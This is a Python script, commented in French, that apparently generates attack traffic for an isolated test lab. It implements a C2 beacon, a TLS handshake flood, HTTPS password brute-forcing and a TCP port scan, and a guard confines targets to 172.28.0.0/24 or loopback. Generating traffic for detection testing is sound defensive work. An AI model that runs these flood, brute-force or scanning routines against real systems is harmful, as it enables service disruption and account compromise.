#!/usr/bin/env python3
"""Attaques connues du laboratoire. À lancer UNIQUEMENT contre ce laboratoire isolé.
  beacon     : balise C2 en HTTPS (petites requêtes régulières)
  flood      : rafale de poignées de main TLS
  bruteforce : essais de mots de passe sur /login en HTTPS
  scan       : balayage de ports TCP"""
import argparse
import json
import random
import socket
import threading
import time
from concurrent.futures import ThreadPoolExecutor

from labclient import request

import ipaddress
import sys

LAB_NET = ipaddress.ip_network("172.28.0.0/24")


def check_target(host):
    """Garde-fou : ces attaques ne visent que le laboratoire isolé (172.28.0.0/24) ou la
    boucle locale. Aucune option ne permet de viser autre chose."""
    try:
        ip = ipaddress.ip_address(socket.gethostbyname(host))
    except (socket.gaierror, ValueError):
        sys.exit(f"cible inconnue : {host}")
    if not (ip in LAB_NET or ip.is_loopback):
        sys.exit(f"refusé : {ip} n'est pas dans le laboratoire ({LAB_NET}) ni en boucle locale.")


def beacon(a):
    end = time.time() + a.duration
    n = errors = 0
    while time.time() < end:
        body = json.dumps({"id": "host-7", "d": "%x" % random.getrandbits(128)}).encode()
        try:
            request(a.host, a.port, "POST", "/beacon", body, a.sni)
            n += 1
        except OSError:
            errors += 1
        time.sleep(a.interval * (1 + random.uniform(-a.jitter, a.jitter)))
    return {"scenario": "tls_beacon", "connexions": n, "erreurs": errors}


def _rate_loop(a, op):
    """Lance `op` à ~a.rate fois par seconde avec a.workers fils pendant a.duration."""
    end = time.time() + a.duration
    count = [0, 0]
    lock = threading.Lock()
    period = a.workers / a.rate

    def worker():
        while time.time() < end:
            t0 = time.time()
            try:
                op()
                ok = 0
            except OSError:
                ok = 1
            with lock:
                count[ok] += 1
            time.sleep(max(0.0, period - (time.time() - t0)))

    ts = [threading.Thread(target=worker) for _ in range(a.workers)]
    [t.start() for t in ts]
    [t.join() for t in ts]
    return count


def flood(a):
    ok, err = _rate_loop(a, lambda: request(a.host, a.port, handshake_only=True, sni=a.sni))
    return {"scenario": "tls_flood", "connexions": ok, "erreurs": err}


def bruteforce(a):
    def op():
        pw = random.choice(["123456", "password", "admin", "azerty", "letmein", "qwerty"])
        body = json.dumps({"u": "admin", "p": pw + str(random.randint(0, 9999))}).encode()
        request(a.host, a.port, "POST", "/login", body, a.sni)
    ok, err = _rate_loop(a, op)
    return {"scenario": "https_bruteforce", "connexions": ok, "erreurs": err}


def scan(a):
    ports = range(1, a.ports + 1)

    def probe(p):
        s = socket.socket()
        s.settimeout(a.timeout)
        try:
            return s.connect_ex((a.host, p)) == 0
        finally:
            s.close()

    with ThreadPoolExecutor(a.workers) as ex:
        opened = [p for p, o in zip(ports, ex.map(probe, ports)) if o]
    return {"scenario": "port_scan", "ports_sondes": a.ports, "ouverts": opened}


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("kind", choices=["beacon", "flood", "bruteforce", "scan"])
    ap.add_argument("--host", default="172.28.0.10")
    ap.add_argument("--port", type=int, default=443)
    ap.add_argument("--duration", type=float, default=30)
    ap.add_argument("--interval", type=float, default=5.0, help="beacon : secondes")
    ap.add_argument("--jitter", type=float, default=0.1, help="beacon : fraction aléatoire")
    ap.add_argument("--rate", type=float, default=100, help="flood/bruteforce : connexions/s")
    ap.add_argument("--workers", type=int, default=8)
    ap.add_argument("--ports", type=int, default=1024, help="scan : ports 1..N")
    ap.add_argument("--timeout", type=float, default=0.3)
    ap.add_argument("--sni", default=None, help="nom de serveur annoncé (défaut : aucun)")
    a = ap.parse_args()
    check_target(a.host)
    res = {"beacon": beacon, "flood": flood, "bruteforce": bruteforce, "scan": scan}[a.kind](a)
    print(json.dumps(res), flush=True)


if __name__ == "__main__":
    main()
